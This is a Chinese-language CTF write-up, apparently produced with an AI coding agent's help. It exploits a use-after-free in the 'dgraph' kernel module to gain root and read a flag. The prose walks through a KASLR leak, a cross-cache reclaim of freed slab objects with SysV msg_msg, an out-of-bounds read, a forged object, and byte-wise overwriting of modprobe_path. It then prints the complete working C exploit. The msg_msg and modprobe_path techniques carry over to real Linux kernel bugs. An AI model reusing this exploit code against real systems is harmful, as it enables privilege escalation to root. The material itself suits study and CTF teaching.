# dgraph: cross-cache UAF to `modprobe_path`

test : codex resume 019f4a66-161f-70f0-a490-1ee591cead94



## 结果

```text
flag{wdnioiacmnioniownic}
```

完整利用程序为 [`poc_cross.c`](poc_cross.c)。

## 环境与目标

题目提供了一个内核模块 `dgraph`，用户态可以通过 `/dev/dgraph` 维护一张有向图：

```c
struct dgraph_node {
    u64 id;
    struct list_head node_link;
    u8 down_depth;
    struct hlist_head refs;
    u64 gen;
    struct hlist_head items;
};

struct dgraph_item {
    struct dgraph_node *owner;
    struct dgraph_node *target;
    struct hlist_node item_link;
    struct hlist_node ref_link;
};
```

`DGRAPH_STORE_REF(a, b)` 建立 `a -> b`，`DGRAPH_DROP_REF(a, b)` 删除边。目标是利用内核模块取得 root 权限并读取 QEMU 作为 virtio 磁盘提供的 flag。

## 1. KASLR 泄露

模块存在一个直接泄露内核函数地址的 ioctl：

```c
case DGRAPH_GIFT:
    gift = (unsigned long)commit_creds;
    copy_to_user((void __user *)arg, &gift, sizeof(gift));
    break;
```

`commit_creds` 与 `modprobe_path` 位于同一个被 KASLR 整体平移的内核映像中。因此，拿到运行时 `commit_creds` 地址后，可以使用链接时符号地址计算 `modprobe_path`：

```c
modprobe_path = gift
    - 0xffffffff811e6200ULL  // link-time commit_creds
    + 0xffffffff84594940ULL; // link-time modprobe_path
```

即：

```text
runtime(modprobe_path)
= runtime(commit_creds)
- linktime(commit_creds)
+ linktime(modprobe_path)
```

`modprobe_path` 是内核在请求自动加载模块或处理未知可执行格式时调用的用户态 helper 路径。将其改为可控脚本后，脚本将由内核以 root 权限执行。

## 2. UAF 根因

漏洞位于 `dgraph_drop_ref()`：

```c
static int dgraph_drop_ref(struct dgraph *dg, u64 owner_id, u64 target_id)
{
    struct dgraph_node *owner = dgraph_find_node(dg, owner_id);
    struct dgraph_node *target = dgraph_find_node(dg, target_id);
    struct dgraph_item *item;

    item = dgraph_find_item(owner, target);
    dgraph_free_item(item);

    if (hlist_empty(&target->items)) {
        list_del(&target->node_link);
        kfree(target);
    }
}
```

`target->items` 是 target 的出边，而 `target->refs` 才是指向 target 的入边。释放节点时只检查 `items`，忽略了仍然存在的 `refs`。

利用时先建立：

```text
dropper  -> target
base[253] -> target
```

然后删除第一条边：

```c
drop(dropper, target);
```

`target` 没有出边，因此被释放；但 `base[253] -> target` 依然存在，且该 `dgraph_item->target` 仍然指向已释放的 `dgraph_node`。之后的图遍历会把 attacker 重占后的内存继续当作 `dgraph_node` 使用。

## 3. 绕过最大深度检查

驱动试图把深度限制在 4：

```c
static int dgraph_walk_down(struct dgraph *dg, struct dgraph_node *node,
                            unsigned int depth)
{
    node->down_depth = depth;

    if (node->gen != dg->mark_gen) {
        node->gen = dg->mark_gen;
        if (depth > DGRAPH_MAX_DEPTH)
            return -E2BIG;
    }

    hlist_for_each_entry(item, &node->items, item_link)
        dgraph_walk_down(dg, item->target, depth + 1);
}
```

问题有两点：

1. 只有节点在本轮 DFS 中第一次访问时才检查深度。
2. 节点即使已被标记，仍会继续递归，并且每次都会执行 `node->down_depth = depth`。

EXP 构造如下图：

```text
                  -> base[0] -> base[1] -> ... -> base[253] -> target
                 /
r1 -------------+--> base[1]
                 +--> ...
                 +--> base[253]

r2 -> base[0]
```

这里有两个细节。

首先，`r1` 对每个 `base[i]` 建一条边。插入采用 `hlist_add_head()`，所以最后插入的 `r1 -> base[253]` 最先被遍历。这样 `target` 会先通过短路径被标记：

```text
r1 -> base[253] -> target
```

随后从 `r2` 出发时，遍历到同一批节点已不会触发 `depth > 4` 检查，但仍会沿着长链递归：

```text
r2 -> base[0] -> ... -> base[253] -> target
```

因此 `target->down_depth` 能被赋值为 `255`。由于字段类型是 `u8`，这同时提供了一个可控字节值来源。

## 4. cross-cache：用 `msg_msg` 重占 UAF 节点

`dgraph_node` 和 `dgraph_item` 大小都落在普通 `kmalloc-64`。长度为 16 的 SysV 消息落在 `kmalloc-cg-64`。两个 slab cache 不共享 freelist，因此需要 cross-cache，而不是普通同 cache UAF 重占。

布局过程：

```text
1. 用 eventfd 填充 kmalloc-64 的 partial slab。
2. 分配 target 节点和其 item，使它们落在可控 slab 页 A。
3. 再用 eventfd 填满 slab A，避免后续 dgraph item 落回该页。
4. 释放 target 和 slab A 内唯一的 item。
5. 关闭 eventfd，使普通 kmalloc-64 页尽可能回收到 buddy allocator。
6. 大量发送 SysV 消息，让 kmalloc-cg-64 从 buddy 取得同一物理页。
```

对应实现：

```c
for (int i = 0; i < FILL; i++)
    efd[i] = eventfd(0, EFD_NONBLOCK);

store(dropper, target);

for (int i = 0; i < FILL; i++)
    efd[FILL + i] = eventfd(0, EFD_NONBLOCK);

drop(dropper, target);

for (int i = 0; i < FILL * 2; i++)
    close(efd[i]);
```

之后喷射 16 个 queue、每个 900 条消息。16-byte payload 的消息对象恰好适合该 cache。

### 为什么要设置 `RLIMIT_NOFILE`

EXP 同时保持约 3000 个 eventfd：

```c
struct rlimit rl = { .rlim_cur = 4096, .rlim_max = 4096 };
setrlimit(RLIMIT_NOFILE, &rl);
```

这提高的是当前进程的 fd 上限，而不是全局文件描述符上限。默认限制通常只有 1024，无法完成 eventfd spray。

## 5. 将 UAF 转为 SysV 消息越界读

关键成员偏移如下：

```text
dgraph_node.down_depth = node + 0x18
msg_msg.m_ts           = msg  + 0x18
dgraph_node.items      = node + 0x30 = message text[0]
```

当悬垂 `target` 被 `msg_msg` 重占后，图遍历写：

```c
node->down_depth = depth;
```

实际上覆写了该消息的 `m_ts` 低字节。长路径令它成为 `0xff`，本来长度为 16 的消息就会被内核认为长度接近 255。

此时使用：

```c
msgrcv(qid, out, sizeof(out) - sizeof(long), type,
       MSG_COPY | IPC_NOWAIT);
```

`MSG_COPY` 不移除消息；内核按损坏后的 `m_ts` 复制，从当前 `msg_msg` 溢出读到相邻消息对象。泄露中包含相邻消息的链表指针、`m_type`、长度和我们嵌入 payload 的 queue/index 标签。

消息的标签设置为：

```c
*(uint64_t *)(m.text + 8) = ((uint64_t)q << 32) | (unsigned int)i;
```

因此泄露后能精确判断相邻对象属于哪个 queue，以及其可回收的 `mtype`。

## 6. 伪造 `dgraph_item`

从 OOB 泄露的 `list.next` 可得相邻 `msg_msg` 的内核地址。EXP 删除该消息，再以相同 `mtype` 重新发送一条，令其重占相同 slot。

伪造消息 payload：

```c
*(uint64_t *)(fake.text + 0) = modprobe_path - 24;
```

对象偏移关系：

```text
fake dgraph_item 起始地址 = msg_msg + 40
fake_item.target           = msg_msg + 48 = fake.text[0]
```

所以该消息被按 `dgraph_item` 解释时：

```text
fake_item.target = modprobe_path - 24
```

减去 24 是为了让之后对伪造节点 `down_depth` 的写正好落在 `modprobe_path` 上：

```text
(modprobe_path + byte - 24) + offsetof(dgraph_node, down_depth)
= modprobe_path + byte
```

## 7. 单字节写原语

每次写一个字节时，EXP 新建一张 dgraph 并重复一次 cross-cache UAF。此时 UAF parent node 被 SysV 消息重占，并设置：

```c
*(uint64_t *)parent.text = item + 56;
```

`item + 56` 是已知 fake item 的 `item_link` 地址。因此，UAF parent 被当作 `dgraph_node` 时形成：

```text
parent->items.first
  -> fake_item.item_link
  -> fake dgraph_item
  -> fake_item.target
  -> modprobe_path + byte - 24
```

图校验走到 fake item 后，会把 `fake_item.target` 当作 `dgraph_node`，执行：

```c
node->down_depth = depth;
```

最终等价于：

```text
modprobe_path[byte] = depth & 0xff
```

### 深度和值的关系

父图中长链长度为 `pdepth` 时：

```text
parent UAF node 深度     = pdepth + 1
fake item target 的深度  = pdepth + 2
```

所以写普通字符 `c` 时：

```c
pdepth = c - 2;
```

例如字符 `/`：

```text
'/' = 0x2f
pdepth = 0x2f - 2 = 45
写入值 = 45 + 2 = 0x2f
```

调试中观察到 `0x2f` 被写成 `0x30`，就是少减了一层导致的 off-by-one；最终 EXP 使用 `path[byte] - 2` 修复。

字符串终止符使用溢出写零：

```text
pdepth = 254
写入值 = 254 + 2 = 256
(u8)256 = 0
```

最终 `/tmp/x\0` 被逐字节写入 `modprobe_path`。最后一个字节会读取 `/proc/sys/kernel/modprobe` 校验，以确认该路径确实已经生效。

## 8. 触发 root helper

覆写完成后：

```text
modprobe_path = "/tmp/x"
```

EXP 创建 `/tmp/x`：

```sh
#!/bin/sh
/bin/cat /dev/vda > /tmp/flag
```

启动脚本将 flag 以只读 virtio 磁盘传入 QEMU：

```text
-drive file=/flag,if=virtio,format=raw,readonly=on
```

随后 EXP 创建一个无法识别格式的可执行文件：

```c
write_all(tfd, "\xff\xff\xff\xff", 4);
execve("/tmp/trigger", argv, envp);
```

内核处理未知二进制格式时会触发模块加载路径，并调用被覆盖后的 `/tmp/x`。该脚本以 root 身份执行，将 `/dev/vda` 内容写入 `/tmp/flag`。

## 利用链总结

```text
DGRAPH_GIFT 泄露 commit_creds
  -> 计算 modprobe_path
  -> DROP_REF 错误释放仍有入边的 target
  -> eventfd / SysV msg cross-cache 重占
  -> down_depth 覆写 msg_msg.m_ts
  -> MSG_COPY 越界读，定位相邻消息
  -> 回收并伪造 dgraph_item
  -> 新 UAF parent 的 items.first 指向 fake item
  -> down_depth 变为逐字节任意值写
  -> 写入 "/tmp/x\\0" 至 modprobe_path
  -> 执行未知格式文件
  -> 内核以 root 身份执行 /tmp/x
  -> 读取 /dev/vda 得到 flag
```





## exp:

```c
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/eventfd.h>
#include <sys/ioctl.h>
#include <sys/msg.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <unistd.h>

#ifndef MSG_COPY
#define MSG_COPY 040000
#endif

/* DGRAPH_STORE_REF / DGRAPH_DROP_REF ioctl 使用的用户态/内核态 ABI。 */
struct dgraph_ref_arg { uint64_t object, target; };
/*
 * 目标内核中，payload 为 16 字节的 SysV 消息落在 kmalloc-cg-64；其 payload
 * 也足以容纳伪造 dgraph_item 所需的字段。
 */
struct msg16 { long mtype; unsigned char text[16]; };
#define DGRAPH_STORE_REF _IOW('D', 1, struct dgraph_ref_arg)
#define DGRAPH_DROP_REF  _IOW('D', 2, struct dgraph_ref_arg)

/*
 * FILL：用于耗尽并归还普通 kmalloc-64 slab 的 eventfd 数量。
 * MSGS/QUEUES：kmalloc-cg-64 喷射规模；更多队列能降低对单一消息链表布局的依赖。
 * DEPTH：通过 UAF 节点先制造初始的 m_ts 低字节 0xff 覆写。
 */
enum { FILL = 1500, MSGS = 900, QUEUES = 16, DEPTH = 254 };
static int dfd;
static uint64_t modprobe_path;

static void die(const char *s) { perror(s); exit(1); }
static void write_all(int fd, const char *buf, size_t len)
{
	while (len) {
		ssize_t n = write(fd, buf, len);
		if (n < 0) die("write");
		buf += n;
		len -= (size_t)n;
	}
}
static void store(uint64_t a, uint64_t b)
{
	struct dgraph_ref_arg arg = { a, b };
	if (ioctl(dfd, DGRAPH_STORE_REF, &arg)) {
		fprintf(stderr, "store(%#llx,%#llx): %s\n",
			(unsigned long long)a, (unsigned long long)b, strerror(errno));
		exit(1);
	}
}
static void drop(uint64_t a, uint64_t b)
{
	struct dgraph_ref_arg arg = { a, b };
	if (ioctl(dfd, DGRAPH_DROP_REF, &arg)) die("drop");
}

/* 创建一个持久图节点，同时不保留它的出边。 */
static void node(uint64_t id, uint64_t scratch)
{
	/*
     * STORE 会在端点不存在时创建它们。删除唯一的边后，id 节点没有出边，
     * 因而可预先创建节点而不影响后续 DFS 路径。
	 */
	store(id, scratch);
	drop(id, scratch);
}

int main(void)
{
	const uint64_t r1 = 0x110000, r2 = 0x110001;
	const uint64_t dropper = 0x110002, target = 0x110003;
	const uint64_t trigger_a = 0x110004, trigger_b = 0x110005;
	const uint64_t base = 0x220000;
	int efd[FILL * 2], qid[QUEUES], pqid[QUEUES];

	setbuf(stdout, NULL);
	/*
     * 每次 cross-cache 尝试需要同时持有 2 * FILL 个 eventfd。常见默认进程
     * 限制是 1024，无法完成喷射。这里调整的是当前进程 rlimit，不是全局 fd 上限。
	 */
	struct rlimit rl = { .rlim_cur = 4096, .rlim_max = 4096 };
	if (setrlimit(RLIMIT_NOFILE, &rl)) die("setrlimit");
	dfd = open("/dev/dgraph", O_RDONLY);
	if (dfd < 0) die("open dgraph");
	{
		/*
         * DGRAPH_GIFT 泄露 commit_creds 的运行时地址。KASLR 对两个符号施加
         * 相同 slide，因此可通过链接时偏移恢复 modprobe_path 的运行时地址。
		 */
		uint64_t gift;
		if (ioctl(dfd, _IOR('D', 3, uint64_t), &gift)) die("gift");
		modprobe_path = gift - 0xffffffff811e6200ULL + 0xffffffff84594940ULL;
	}

	/*
     * 构造绕过 DGRAPH_MAX_DEPTH（4）的图。
	 *
     * r1 直接指向所有链节点。由于插入采用 hlist_add_head，最后插入的
     * r1 -> base[253] 会最先被遍历。因此在检查 r2 前，target 已通过短路径
     * r1 -> base[253] -> target 被标记。后续访问会跳过深度检查，但仍会写入
     * node->down_depth 并继续递归子边。
	 *
     * r2 -> base 刻意在 base[253] -> target 之后插入，使后续 DFS 能在深度
     * 255 到达 target。
	 */
	for (int i = 0; i < DEPTH; i++) store(r1, base + i);
	for (int i = 0; i + 1 < DEPTH; i++) store(base + i, base + i + 1);
	node(r2, 0x330000);
	node(dropper, 0x330001);
	node(trigger_a, 0x330002);
	node(trigger_b, 0x330003);

	/*
     * cross-cache 布局的前半部分。eventfd_ctx 使用普通 kmalloc-64；占满已有
     * partial slab 后，后续 target 节点和 item 更可能进入一张新的、可隔离的 slab 页。
	 */
	for (int i = 0; i < FILL; i++) {
		efd[i] = eventfd(0, EFD_NONBLOCK);
		if (efd[i] < 0) die("eventfd pre");
	}

/* target 节点与该边的 item 占据选定的普通 kmalloc-64 slab。 */
	store(dropper, target);
	for (int i = 0; i < FILL; i++) {
		efd[FILL + i] = eventfd(0, EFD_NONBLOCK);
		if (efd[FILL + i] < 0) die("eventfd mid");
	}

	/*
     * 仅在 slab A 被填满后创建这条入边，确保其 dgraph_item 不占据 target 所在
     * slab 的 slot。下面释放 target 后，它保留悬垂 item->target 指针。
	 */
	store(base + DEPTH - 1, target);
	store(r2, base);              /* 长路径现在可到达已被标记的 target。 */
	/*
     * 触发漏洞：dgraph_drop_ref 仅因 target->items 为空便释放 target，却忽略
     * base[253] 仍指向它。后者 item 的 target 指针由此成为悬垂 dgraph_node 指针。
	 */
	drop(dropper, target);
	puts("[+] dangling target prepared");

	/*
     * 释放普通 cache 喷射。slab 页回到 buddy 后，另一 cache 的分配可能获得同一
     * 物理页，这就是 kmalloc-64 -> kmalloc-cg-64 的 cross-cache 转换。
	 */
	for (int i = 0; i < FILL * 2; i++) close(efd[i]);

	for (int q = 0; q < QUEUES; q++) {
		qid[q] = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
		if (qid[q] < 0) die("msgget");
		for (int i = 0; i < MSGS; i++) {
			struct msg16 m;
			memset(&m, 0, sizeof(m));
			m.mtype = i + 1;
			/*
             * 保持 text[0..7] 为零：若该消息重占 target，它对应
             * dgraph_node.items.first，初始必须看起来像空 hlist。text[8..15]
             * 保存标签，用于 MSG_COPY 泄露相邻对象后定位该消息。
			 */
			*(uint64_t *)(m.text + 8) = ((uint64_t)q << 32) | (unsigned int)i;
			if (msgsnd(qid[q], &m, sizeof(m.text), 0)) die("msgsnd");
		}
	}
	puts("[+] kmalloc-cg-64 messages sprayed");

	/*
     * 不增加有效图拓扑，仅触发一次新的校验。遍历悬垂 target 时，重占它的
     * msg_msg 会被当作 dgraph_node；偏移 0x18 的 down_depth 覆盖
     * msg_msg.m_ts 的低字节。DFS 到达深度 255，使 16 字节消息被视为 255 字节。
	 */
	store(trigger_a, trigger_b);

	for (int q = 0; q < QUEUES; q++) {
		for (int i = 0; i < MSGS; i++) {
			unsigned char out[0x300];
			ssize_t n = msgrcv(qid[q], out, sizeof(out) - sizeof(long), i,
					   MSG_COPY | IPC_NOWAIT);
			if (n > 16) {
				printf("[+] hit queue=%d index=%d length=%zd\n", q, i, n);
				for (ssize_t j = 0; j < n && j < 255; j++)
					printf("%02x%c", out[sizeof(long) + j], j % 16 == 15 ? '\n' : ' ');
				putchar('\n');
					/*
                     * 损坏消息后的对象是普通 msg_msg。其标签给出逻辑 queue/index；
                 * list.next 指向下一条 type 唯一的消息，可精准释放并立即重占为
                 * 可控 fake item。
				 */
				for (size_t off = 16; off + 64 <= (size_t)n; off += 8) {
					uint64_t type = *(uint64_t *)(out + sizeof(long) + off + 16);
					uint64_t len = *(uint64_t *)(out + sizeof(long) + off + 24);
					uint64_t tag = *(uint64_t *)(out + sizeof(long) + off + 56);
					if (type && type <= MSGS && len == 16 && (tag >> 32) < QUEUES)
						printf("[+] neighbor q=%u i=%u next=%#llx prev=%#llx\n",
						       (unsigned)(tag >> 32), (unsigned)tag,
						       *(unsigned long long *)(out + sizeof(long) + off),
						       *(unsigned long long *)(out + sizeof(long) + off + 8));
					if (type && type < MSGS && len == 16 && (tag >> 32) < QUEUES) {
						unsigned int nq = tag >> 32, ni = (unsigned int)tag;
						struct msg16 recycled, fake;
						uint64_t item = *(uint64_t *)(out + sizeof(long) + off);
						if (msgrcv(qid[nq], &recycled, sizeof(recycled.text), ni + 2, 0) < 0)
							die("remove neighbor");
						memset(&fake, 0, sizeof(fake));
						fake.mtype = ni + 2;
							/*
                             * 下一条消息位于泄露出的 list.next 地址 item。伪造的
                             * dgraph_item 从 msg_msg + 40 开始，text[0] 即别名
                             * fake_item.target（msg_msg + 48）。减去 24 是为了抵消
                             * dgraph_node.down_depth 偏移，使后续 DFS 写入恰好落在
                             * modprobe_path 本身。
							 */
						*(uint64_t *)(fake.text + 0) = modprobe_path - 24;
						*(uint64_t *)(fake.text + 8) = 0;
						if (msgsnd(qid[nq], &fake, sizeof(fake.text), 0)) die("reuse neighbor");
						printf("[+] fake item reoccupied at %#llx, hlist=%#llx\n",
						       (unsigned long long)item, (unsigned long long)(item + 56));

							/*
                             * 关闭 fd 会销毁第一张图及其悬垂图对象。fake item 位于
                             * SysV 消息中，仍然存活。下方每个字节使用新图，避免
                             * 分配器状态和校验标记累积。
							 */
						close(dfd);
						dfd = open("/dev/dgraph", O_RDONLY);
						if (dfd < 0) die("reopen dgraph");
						const unsigned char path[] = "/tmp/x";
							/* 分别写入 "/tmp/x\\0" 的七个字节。 */
							for (int byte = 0; byte <= 6; byte++) {
							int done = 0;
							int tries = (byte == 6) ? 8 : 4;
							for (int attempt = 0; attempt < tries && !done; attempt++) {
								uint64_t ids = 0x510000 + (uint64_t)(byte * 4 + attempt) * 0x10000;
								const uint64_t pr1 = ids, pr2 = ids + 1;
								const uint64_t pd = ids + 2, pt = ids + 3;
								const uint64_t pa = ids + 4, pb = ids + 5;
								const uint64_t pbase = ids + 0x1000;
									/*
                                     * 写路径中，重占的 parent 节点深度为 pdepth + 1，
                                     * 再经过 fake item 一条边后，fake_item.target 深度为
                                     * pdepth + 2。down_depth 是 u8，故字符 c 需要
                                     * pdepth = c - 2；终止 NUL 使用 254 + 2 回绕为零。
                                     * 对 NUL 保留少量候选值，并通过 /proc/sys/kernel/modprobe 校验。
									 */
									const int pdepth = (byte == 6) ? (248 + attempt) : (path[byte] ? path[byte] - 2 : 254);
								const unsigned char target_len = path[byte] ? path[byte] - 1 : 1;
									/*
                                     * 以更新后的 fake target 重占已知消息 slot：
                                     * (modprobe_path + byte - 24)->down_depth 的写入恰好落在
                                     * modprobe_path[byte]。
									 */
								if (msgrcv(qid[nq], &recycled, sizeof(recycled.text), ni + 2, 0) < 0)
									die("retarget fake item");
								memset(&fake, 0, sizeof(fake));
								fake.mtype = ni + 2;
								*(uint64_t *)(fake.text + 0) = modprobe_path + byte - 24;
								if (msgsnd(qid[nq], &fake, sizeof(fake.text), 0)) die("respray fake item");

									/*
                                     * 为 parent 节点重建 UAF/cross-cache 流程。其被重占后的
                                     * msg_msg 在下方配置为让 parent->items 指向持久 fake item 的
                                     * hlist 节点。
									 */
								for (int k = 0; k < pdepth; k++) store(pr1, pbase + k);
								for (int k = 0; k + 1 < pdepth; k++) store(pbase + k, pbase + k + 1);
								node(pr2, 0x530000); node(pd, 0x530001);
								node(pa, 0x530002); node(pb, 0x530003);
								for (int k = 0; k < FILL; k++) {
									efd[k] = eventfd(0, EFD_NONBLOCK);
									if (efd[k] < 0) die("eventfd parent pre");
								}
								store(pd, pt);
								for (int k = 0; k < FILL; k++) {
									efd[FILL + k] = eventfd(0, EFD_NONBLOCK);
									if (efd[FILL + k] < 0) die("eventfd parent mid");
								}
								store(pbase + pdepth - 1, pt);
								store(pr2, pbase);
								drop(pd, pt);
								for (int k = 0; k < FILL * 2; k++) close(efd[k]);
								for (int qq = 0; qq < QUEUES; qq++) {
									pqid[qq] = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
									if (pqid[qq] < 0) die("parent msgget");
									for (int k = 0; k < MSGS; k++) {
										struct msg16 parent;
										memset(&parent, 0, sizeof(parent));
										parent.mtype = k + 1;
											/*
                                             * 重占后的 parent 节点中，items.first 偏移为 48，
                                             * 正好对应 parent.text[0]。fake_item.item_link 位于
                                             * msg_msg + 56，遍历器会将它识别为第一条 item，并沿
                                             * fake_item.target 走到字节写入目标。
											 */
											*(uint64_t *)parent.text = item + 56;
										if (msgsnd(pqid[qq], &parent, sizeof(parent.text), 0)) die("parent msgsnd");
									}
								}
									/*
                                     * 最后的 STORE 触发校验。遍历会到达 parent UAF 消息，跟随
                                     * fake item，并向 modprobe_path 完成预期的单字节 down_depth 写。
									 */
									store(pa, pb);
								if (byte == 6) {
									char mod[32] = {0};
									int mf = open("/proc/sys/kernel/modprobe", O_RDONLY);
									if (mf < 0) die("open modprobe");
									ssize_t rn = read(mf, mod, sizeof(mod) - 1);
									if (rn < 0) die("read modprobe");
									close(mf);
									if (rn >= 7 && memcmp(mod, "/tmp/x\n", 7) == 0) {
										done = 1;
										printf("[+] modprobe_path fixed after candidate=%d\n", pdepth);
									}
								} else {
									for (int qq = 0; qq < QUEUES; qq++) for (int k = 0; k < MSGS; k++) {
										unsigned char check[128];
										ssize_t got = msgrcv(pqid[qq], check, sizeof(check) - sizeof(long), k,
												    MSG_COPY | IPC_NOWAIT);
										if (got == target_len)
											done = 1,
											printf("[+] parent hit q=%d i=%d; wrote modprobe_path[%d]=%#x\n",
											       qq, k, byte, path[byte]);
									}
								}
								close(dfd);
								dfd = open("/dev/dgraph", O_RDONLY);
								if (dfd < 0) die("next dgraph");
							}
							if (!done) die("cross-cache retry exhausted");
						}
							{
								/*
                                 * modprobe_path 现在指向由 root 执行的 helper。QEMU 启动脚本
                                 * 将 /flag 作为 /dev/vda 暴露给 guest，而不是普通路径，所以 helper
                                 * 读取该块设备。
								 */
							int fd = open("/tmp/x", O_WRONLY | O_CREAT | O_TRUNC, 0755);
							if (fd < 0) die("open /tmp/x");
							write_all(fd,
								  "#!/bin/sh\n"
								  "/bin/cat /dev/vda > /tmp/flag\n",
								  strlen("#!/bin/sh\n"
									 "/bin/cat /dev/vda > /tmp/flag\n"));
							close(fd);
							if (chmod("/tmp/x", 0755)) die("chmod /tmp/x");
							int tfd = open("/tmp/trigger", O_WRONLY | O_CREAT | O_TRUNC, 0755);
							if (tfd < 0) die("open /tmp/trigger");
							write_all(tfd, "\xff\xff\xff\xff", 4);
							close(tfd);
							if (chmod("/tmp/trigger", 0755)) die("chmod /tmp/trigger");
								/* 无法识别的可执行格式会触发 modprobe helper。 */
								if (fork() == 0) {
								char *const argv[] = { "/tmp/trigger", NULL };
								char *const envp[] = { NULL };
								execve("/tmp/trigger", argv, envp);
								_exit(1);
							}
								/*
                                 * 遍历协议族作为备用模块加载触发源，与无效二进制的 exec 路径并行等待。
								 */
								for (int fam = 0; fam < 256; fam++) {
								int s = socket(fam, SOCK_DGRAM, 0);
								if (s >= 0) close(s);
								s = socket(fam, SOCK_STREAM, 0);
								if (s >= 0) close(s);
								s = socket(fam, SOCK_RAW, 0);
								if (s >= 0) close(s);
							}
							for (int i = 0; i < 100; i++) {
								int f = open("/tmp/flag", O_RDONLY);
								if (f >= 0) {
									char buf[256];
									ssize_t n = read(f, buf, sizeof(buf) - 1);
									if (n < 0) die("read /tmp/flag");
									buf[n] = 0;
									puts("[+] flag:");
									puts(buf);
									close(f);
									break;
								}
								usleep(100000);
							}
						}
						return 0;
					}
				}
			}
		}
	}
	for (int q = 0; q < QUEUES; q++) msgctl(qid[q], IPC_RMID, NULL);
	return 0;
}

```

